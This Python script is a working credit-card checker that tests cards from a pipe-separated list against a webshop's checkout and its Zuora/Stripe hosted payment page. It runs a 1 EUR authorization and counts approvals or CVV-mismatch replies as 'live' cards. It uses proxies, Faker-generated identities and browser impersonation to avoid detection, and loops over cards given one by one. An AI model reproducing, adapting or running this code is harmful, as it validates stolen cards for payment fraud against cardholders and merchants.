import base64
from random import randint
import random, hashlib,asyncio,json
import time
from urllib.parse import quote
import uuid
from faker import Faker
from curl_cffi.requests import AsyncSession
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.asymmetric import padding

class cse:
    def __init__(self, publicKey: str, number: str, month: str, year: str, cvv: str, ip: str = '') -> None:
        self.__formatCse = f"#{ip}#{number}#{cvv}#{str(int(month)).zfill(2)}#{year}" if ip else f"#{number}#{cvv}#{str(int(month)).zfill(2)}#{year}"
        self.__publicKey = serialization.load_pem_public_key(f"-----BEGIN PUBLIC KEY-----\n{publicKey.strip()}\n-----END PUBLIC KEY-----".encode("utf-8"))

    def encrypt(self) -> str:
        format_base64 = base64.b64encode(self.__formatCse.encode("utf-8"))
        encrypted = self.__publicKey.encrypt(format_base64, padding.PKCS1v15())
        encrypted_base64 = base64.b64encode(encrypted).decode("utf-8")
        return encrypted_base64    

    def encryptUrlEncoded(self) -> str:
        return quote(self.encrypt())

class Response:
    def __init__(self, **kwargs):
        self.data = kwargs
    def update(self, **kwargs):
        self.data.update(kwargs)
        return self
    def final(self):
        return json.dumps(self.data)

class TWOBE:
    @staticmethod
    def getcard(card: str, mm_fmt: int = 2, yy_fmt: int = 4) -> dict:
        cc, mm, yy, cvv = card.split("|")
        mm = mm.lstrip('0') or '0' if mm_fmt == 1 else mm
        yy = ('20' + yy if yy_fmt == 4 else yy) if len(yy) == 2 else (yy[-2:] if yy_fmt == 2 else yy)
        return {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv}

    @staticmethod
    def find_between(s: str, first: str, last: str) -> str | None:
        try:return s.split(first, 1)[1].split(last, 1)[0]
        except IndexError:return None
    
    @staticmethod
    def save_response(response:str) -> bool:
        with open("response.html", "w", encoding='utf-8') as file:
            file.write(f"{response}")
        return True

    @staticmethod
    def live(response:str) -> bool:
        lives_res = ["Your card's security code is incorrect.","Approved"]
        if response in lives_res:
            return True
        else:
            return False
    
    @staticmethod
    def userdata() -> dict:
        fake = Faker('en_US')
        first_name = fake.first_name()
        last_name = fake.last_name()
        gender = fake.simple_profile()['sex']
        street_number = str(fake.building_number())
        street_name = fake.street_name()
        apartment = f"Apt {random.randint(1, 99)}" if random.random() < 0.3 else ""
        city = fake.city()
        state = fake.state()
        postcode = fake.postcode()
        full_address = f"{street_number} {street_name}{', ' + apartment if apartment else ''}, {city}, {state} {postcode}"
        email = f"{fake.email().split('@')[0]}{randint(1, 99999)}@{fake.email().split('@')[1]}"
        phone = fake.phone_number()
        username = f"{first_name.lower()}{random.randint(1000, 9999)}"
        user_data = {
            "full_name": f"{first_name} {last_name}",
            "first_name": first_name,
            "last_name": last_name,
            "gender": gender,
            "street_number": street_number,
            "street_name": street_name,
            "apartment": apartment,
            "full_address": full_address,
            "city": city,
            "state": state,
            "state_abbreviation": fake.state_abbr(),
            "postcode": postcode,
            "email": email,
            "phone": "2"+str(randint(100,999))+str(randint(100,999))+str(randint(100,999)),
            "username": username,
        }
        return user_data
    
    @staticmethod
    async def get_proxy_ip(session) -> str:
        try:
            response = await session.get('http://httpbin.org/ip', timeout=10)
            import json
            data = json.loads(response.text)
            return data.get('origin', 'Unknown')
        except Exception:
            return "Unknown"

    @staticmethod
    async def compute_hash(input_str):
        return hashlib.sha256(input_str.encode()).hexdigest()

    @staticmethod
    async def proof_of_work(client_id, target_prefix, params):
        n = 0
        while True:
            combined = f"{client_id}:{n}:{','.join(params)}"
            hash_result = await TWOBE.compute_hash(combined)
            if hash_result.startswith(target_prefix):
                print(f"Valid PoW Found! Nonce: {n}")
                return n
            n += 1

class chk:
    @staticmethod
    async def code(card:str,prox:str = None) -> dict:
        card_data = TWOBE.getcard(card)
        retrys = 0
        proxy = prox if prox else None
        if proxy and not proxy.startswith(('http://', 'https://')):
            proxy = 'http://' + proxy
        userdata = TWOBE.userdata()

        Result = Response(tarjeta=card,message="Unknown response",status=False,time=0, ip="192.168.43.1",price="$1")
        time_ini = time.time()
        while retrys < 5:
            try:
                proxies = {"http": proxy, "https": proxy} if proxy else None
                async with AsyncSession(impersonate="chrome110", proxies=proxies) as session:
                    res = None
                    ########### code start #############

                    response = await session.get(
                        "https://www.chaos.com/es",
                        headers={
                            "accept":"text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
                            "accept-language":"es-419,es;q=0.6",
                            "cache-control":"no-cache",
                            "pragma":"no-cache",
                            "priority":"u=0, i",
                            "sec-ch-ua":"\"Chromium\";v=\"142\", \"Brave\";v=\"142\", \"Not_A Brand\";v=\"99\"",
                            "sec-ch-ua-mobile":"?0",
                            "sec-ch-ua-platform":"\"Windows\"",
                            "sec-fetch-dest":"document",
                            "sec-fetch-mode":"navigate",
                            "sec-fetch-site":"none",
                            "sec-fetch-user":"?1",
                            "sec-gpc":"1",
                            "upgrade-insecure-requests":"1",
                            "user-agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36"
                        }
                    )
                    text = response.text

                    body = """{"ratePlan":"8a129e8a96adf8660196ce27d53f674a","quantity":1}"""

                    response = await session.post(
                        "https://orders.chaos.com/api/v1/webshop/cart/product",
                        headers={
                            "sec-ch-ua-platform":"\"Windows\"",
                            "Referer":"https://www.chaos.com/",
                            "User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36",
                            "sec-ch-ua":"\"Chromium\";v=\"142\", \"Brave\";v=\"142\", \"Not_A Brand\";v=\"99\"",
                            "Content-Type":"application/json",
                            "sec-ch-ua-mobile":"?0"
                        },
                        data=body
                    )
                    text = response.text

                    body = """{"email":"email@gmail.com"}"""

                    response = await session.post(
                        "https://orders.chaos.com/api/v1/webshop/cart",
                        headers={
                            "sec-ch-ua-platform":"\"Windows\"",
                            "Referer":"https://www.chaos.com/",
                            "User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36",
                            "sec-ch-ua":"\"Chromium\";v=\"142\", \"Brave\";v=\"142\", \"Not_A Brand\";v=\"99\"",
                            "Content-Type":"application/json",
                            "sec-ch-ua-mobile":"?0"
                        },
                        data=body
                    )
                    text = response.text

                    body = """{"zipCode":"90703","city":"Cerritos","country":"US","address":"12725 Center Ct Dr S"}"""

                    response = await session.post(
                        "https://orders.chaos.com/api/v1/webshop/validate/address",
                        headers={
                            "sec-ch-ua-platform":"\"Windows\"",
                            "Referer":"https://www.chaos.com/",
                            "User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36",
                            "sec-ch-ua":"\"Chromium\";v=\"142\", \"Brave\";v=\"142\", \"Not_A Brand\";v=\"99\"",
                            "Content-Type":"application/json",
                            "sec-ch-ua-mobile":"?0"
                        },
                        data=body
                    )
                    text = response.text
                    
                    body = {"pageId":"8a12989f87b6eec70187c1f5d5aa7860"}

                    response = await session.post(
                        "https://orders.chaos.com/api/v1/webshop/payments/page-signature",
                        headers={
                            "accept":"*/*",
                            "accept-language":"es-419,es;q=0.5",
                            "cache-control":"no-cache",
                            "content-type":"application/json",
                            "origin":"https://www.chaos.com",
                            "pragma":"no-cache",
                            "priority":"u=1, i",
                            "referer":"https://www.chaos.com/",
                            "sec-ch-ua":"\"Chromium\";v=\"142\", \"Brave\";v=\"142\", \"Not_A Brand\";v=\"99\"",
                            "sec-ch-ua-mobile":"?0",
                            "sec-ch-ua-platform":"\"Windows\"",
                            "sec-fetch-dest":"empty",
                            "sec-fetch-mode":"cors",
                            "sec-fetch-site":"same-site",
                            "sec-gpc":"1",
                            "user-agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36"
                        },
                        json=body
                    )
                    text = response.json()
                    
                    key = text['key']
                    signature = text['signature']
                    tenantId = text['tenantId']
                    token = text['token']

                    instance = cse(
                        publicKey = key,
                        number = card_data['cc'],
                        month = card_data['mm'],
                        year = (card_data['yy'] if len(card_data['yy']) == 4 else "20"+card_data['yy']),
                        cvv = card_data['cvv'],
                        ip = '45.174.89.228'
                    )
                    resultNormal  = instance.encrypt()

                    response = await session.get(
                        "https://www.zuora.com/apps/PublicHostedPageLite.do",
                        params={
                            "method":"requestPage",
                            "host":"https://www.chaos.com/es/pricing",
                            "fromHostedPage":"true",
                            "signature": signature,
                            "token":token,
                            "tenantId":tenantId,
                            "style":"inline",
                            "id":"8a12989f87b6eec70187c1f5d5aa7860",
                            "submitEnabled":"true",
                            "locale":"en",
                            "authorizationAmount":"1",
                            "field_currency":"EUR",
                            "customizeErrorRequired":"true",
                            "zlog_level":"warn"
                        },
                        headers={
                            "accept":"text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
                            "accept-language":"es-419,es;q=0.5",
                            "cache-control":"no-cache",
                            "pragma":"no-cache",
                            "priority":"u=0, i",
                            "referer":"https://www.chaos.com/",
                            "sec-ch-ua":"\"Chromium\";v=\"142\", \"Brave\";v=\"142\", \"Not_A Brand\";v=\"99\"",
                            "sec-ch-ua-mobile":"?0",
                            "sec-ch-ua-platform":"\"Windows\"",
                            "sec-fetch-dest":"iframe",
                            "sec-fetch-mode":"navigate",
                            "sec-fetch-site":"cross-site",
                            "sec-fetch-storage-access":"none",
                            "sec-fetch-user":"?1",
                            "sec-gpc":"1",
                            "upgrade-insecure-requests":"1",
                            "user-agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36"
                        }
                    )
                    text = response.text
                    
                    xjd28s_6sk = text.split('<input type="hidden" name="xjd28s_6sk" id="xjd28s_6sk" value="')[1].split('"')[0]
                    stripePublishableKey = text.split('<input type="hidden" name="stripePublishableKey" id="stripePublishableKey" value="')[1].split('"')[0]
                    token = text.split('<input type="hidden" name="token" id="token" value="')[1].split('"')[0]
                    tenantId = text.split('<input type="hidden" name="tenantId" id="tenantId" value="')[1].split('"')[0]
                    signature = text.split('<input type="hidden" name="signature" id="signature" value="')[1].split('"')[0]
                    id = text.split('<input type="hidden" name="id" id="id" value="')[1].split('"')[0]

                    data = {
                        'method': 'submitPage',
                        'id': id,
                        'tenantId': tenantId,
                        'token': token,
                        'signature': signature,
                        'paymentGateway': '',
                        'field_authorizationAmount': '1',
                        'field_screeningAmount': '',
                        'field_currency': 'EUR',
                        'field_key': key,
                        'locale': 'en',
                        'field_style': 'inline',
                        'jsVersion': '',
                        'field_submitEnabled': 'true',
                        'field_callbackFunctionEnabled': '',
                        'field_signatureType': '',
                        'host': 'https://www.chaos.com/es/pricing',
                        'encrypted_fields': '#field_ipAddress#field_creditCardNumber#field_cardSecurityCode#field_creditCardExpirationMonth#field_creditCardExpirationYear',
                        'encrypted_values': resultNormal,
                        'customizeErrorRequired': 'true',
                        'fromHostedPage': 'true',
                        'isGScriptLoaded': 'false',
                        'is3DSEnabled': '',
                        'checkDuplicated': '',
                        'captchaRequired': '',
                        'captchaSiteKey': '',
                        'field_mitConsentAgreementSrc': '',
                        'field_mitConsentAgreementRef': '',
                        'field_mitCredentialProfileType': '',
                        'field_agreementSupportedBrands': '',
                        'paymentGatewayType': 'Stripe',
                        'paymentGatewayVersion': '2',
                        'is3DS2Enabled': 'true',
                        'cardMandateEnabled': 'false',
                        'zThreeDs2TxId': '',
                        'threeDs2token': '',
                        'threeDs2Sig': '',
                        'threeDs2Ts': '',
                        'threeDs2OnStep': '',
                        'threeDs2GwData': '',
                        'doPayment': '',
                        'storePaymentMethod': '',
                        'documents': '',
                        'xjd28s_6sk': xjd28s_6sk,
                        'pmId': '',
                        'button_outside_force_redirect': 'false',
                        'browserScreenHeight': '1050',
                        'browserScreenWidth': '1680',
                        'field_passthrough1': '',
                        'field_passthrough2': '',
                        'field_passthrough3': '',
                        'field_passthrough4': '',
                        'field_passthrough5': '',
                        'field_passthrough6': '',
                        'field_passthrough7': '',
                        'field_passthrough8': '',
                        'field_passthrough9': '',
                        'field_passthrough10': '',
                        'field_passthrough11': '',
                        'field_passthrough12': '',
                        'field_passthrough13': '',
                        'field_passthrough14': '',
                        'field_passthrough15': '',
                        'stripePublishableKey': stripePublishableKey,
                        'isRSIEnabled': 'false',
                        'radarSessionId': '',
                        'field_accountId': '',
                        'field_gatewayName': '',
                        'field_deviceSessionId': '',
                        'field_ipAddress': '',
                        'field_useDefaultRetryRule': '',
                        'field_paymentRetryWindow': '',
                        'field_maxConsecutivePaymentFailures': '',
                        'field_creditCardType': 'Visa',
                        'field_creditCardNumber': '',
                        'field_creditCardExpirationMonth': '',
                        'field_creditCardExpirationYear': '',
                        'field_cardSecurityCode': '',
                        'field_creditCardHolderName': 'juan XD',
                        'encodedZuoraIframeInfo': 'eyJpc0Zvcm1FeGlzdCI6dHJ1ZSwiaXNGb3JtSGlkZGVuIjpmYWxzZSwienVvcmFFbmRwb2ludCI6Imh0dHBzOi8vd3d3Lnp1b3JhLmNvbS9hcHBzLyIsImZvcm1XaWR0aCI6NDg4LjQsImZvcm1IZWlnaHQiOjM5MC44LCJsYXlvdXRTdHlsZSI6ImJ1dHRvbkluc2lkZSIsInp1b3JhSnNWZXJzaW9uIjoiIiwiZm9ybUZpZWxkcyI6W3siaWQiOiJmb3JtLWVsZW1lbnQtY3JlZGl0Q2FyZFR5cGUiLCJleGlzdHMiOnRydWUsImlzSGlkZGVuIjpmYWxzZX0seyJpZCI6ImlucHV0LWNyZWRpdENhcmROdW1iZXIiLCJleGlzdHMiOnRydWUsImlzSGlkZGVuIjpmYWxzZX0seyJpZCI6ImlucHV0LWNyZWRpdENhcmRFeHBpcmF0aW9uWWVhciIsImV4aXN0cyI6dHJ1ZSwiaXNIaWRkZW4iOmZhbHNlfSx7ImlkIjoiaW5wdXQtY3JlZGl0Q2FyZEhvbGRlck5hbWUiLCJleGlzdHMiOnRydWUsImlzSGlkZGVuIjpmYWxzZX0seyJpZCI6ImlucHV0LWNyZWRpdENhcmRDb3VudHJ5IiwiZXhpc3RzIjpmYWxzZSwiaXNIaWRkZW4iOnRydWV9LHsiaWQiOiJpbnB1dC1jcmVkaXRDYXJkU3RhdGUiLCJleGlzdHMiOmZhbHNlLCJpc0hpZGRlbiI6dHJ1ZX0seyJpZCI6ImlucHV0LWNyZWRpdENhcmRBZGRyZXNzMSIsImV4aXN0cyI6ZmFsc2UsImlzSGlkZGVuIjp0cnVlfSx7ImlkIjoiaW5wdXQtY3JlZGl0Q2FyZEFkZHJlc3MyIiwiZXhpc3RzIjpmYWxzZSwiaXNIaWRkZW4iOnRydWV9LHsiaWQiOiJpbnB1dC1jcmVkaXRDYXJkQ2l0eSIsImV4aXN0cyI6ZmFsc2UsImlzSGlkZGVuIjp0cnVlfSx7ImlkIjoiaW5wdXQtY3JlZGl0Q2FyZFBvc3RhbENvZGUiLCJleGlzdHMiOmZhbHNlLCJpc0hpZGRlbiI6dHJ1ZX0seyJpZCI6ImlucHV0LXBob25lIiwiZXhpc3RzIjpmYWxzZSwiaXNIaWRkZW4iOnRydWV9LHsiaWQiOiJpbnB1dC1lbWFpbCIsImV4aXN0cyI6ZmFsc2UsImlzSGlkZGVuIjp0cnVlfV19',
                    }
                    response = await session.post(
                        "https://www.zuora.com/apps/PublicHostedPageLite.do",
                        headers={
                            "accept":"application/json, text/javascript, */*; q=0.01",
                            "accept-language":"es-419,es;q=0.5",
                            "cache-control":"no-cache",
                            "content-type":"application/x-www-form-urlencoded; charset=UTF-8",
                            "origin":"https://www.zuora.com",
                            "pragma":"no-cache",
                            "priority":"u=1, i",
                            "referer":"https://www.zuora.com/apps/PublicHostedPageLite.do?method=requestPage&host=https%3A%2F%2Fwww.chaos.com%2Fes%2Fpricing&fromHostedPage=true&signature=ikBcZ7mv9qWLBnASobrumJnidyFi%2FPL3copcoqy8ZLHZvRr04EaKLi8BdXhCqF02M4hTTblbot4ZpvAVkJOfVeihofNsXr1caL%2BmigJiDuaxmUiPGPCR2D5VHlqcjYzXLCKR00HQHp2rFMPexhG%2BomO9q%2B46NYQhf0iEm%2FC3mFzkQREr%2FsyZiWBOiqNLZSt9P7pgHoNzmevpRD%2BHk1NibFoGbizGotm8Y%2BZ1WP8E%2BMVDpKZEwyc98bAVFUEfvFN7C9Mon7e4XKJJvaFAyIF7afvqevCsR2Dfh3UcSUQGXibSUuf5xsX5kNXrLQmQqSrCQmt5waTE0rqr5tk8dKXViA%3D%3D&token=lVqn79rQ3Uklj6ZfxbSW5m4FMuxQARzs&tenantId=6466&style=inline&id=8a12989f87b6eec70187c1f5d5aa7860&submitEnabled=true&locale=en&authorizationAmount=581.9&field_currency=EUR&customizeErrorRequired=true&zlog_level=warn",
                            "sec-ch-ua":"\"Chromium\";v=\"142\", \"Brave\";v=\"142\", \"Not_A Brand\";v=\"99\"",
                            "sec-ch-ua-mobile":"?0",
                            "sec-ch-ua-platform":"\"Windows\"",
                            "sec-fetch-dest":"empty",
                            "sec-fetch-mode":"cors",
                            "sec-fetch-site":"same-origin",
                            "sec-fetch-storage-access":"none",
                            "sec-gpc":"1",
                            "user-agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36",
                            "x-requested-with":"XMLHttpRequest"
                        },
                        data=data
                    )
                    text = response.text

                    try:
                        res_json = json.loads(text)
                    except:
                        res_json = {}
                    
                    with open("res.html", "w", encoding="utf-8") as file:
                        file.write(text)
                    
                    authorize_result = res_json.get("AuthorizeResult")
                    status = authorize_result is not None
                    if status:
                        res = res_json.get("AuthorizeResult", text)
                    else:
                        res = res_json.get("errorMessage", text)

                    if "Your card's security code is incorrect." in res:
                        res = "Your card's security code is incorrect."

                    if "ChallengeRequired" in res:
                        res = "ChallengeRequired"

                    ########### code end #############
                    Result.update(tarjeta=card,message=res,status=TWOBE.live(res),time=(time.time()-time_ini),ip=await TWOBE.get_proxy_ip(session))
                    #TWOBE.save_response(response.text)
                    return Result.final()
            except Exception as e:
                retrys += 1
                print(e)
                continue
        return Result.final()
    
if __name__ == "__main__":
    proxy = input("Proxy: ")
    while True:
        card = input("Enter Card: ")
        print(asyncio.run(chk.code(card, proxy)))    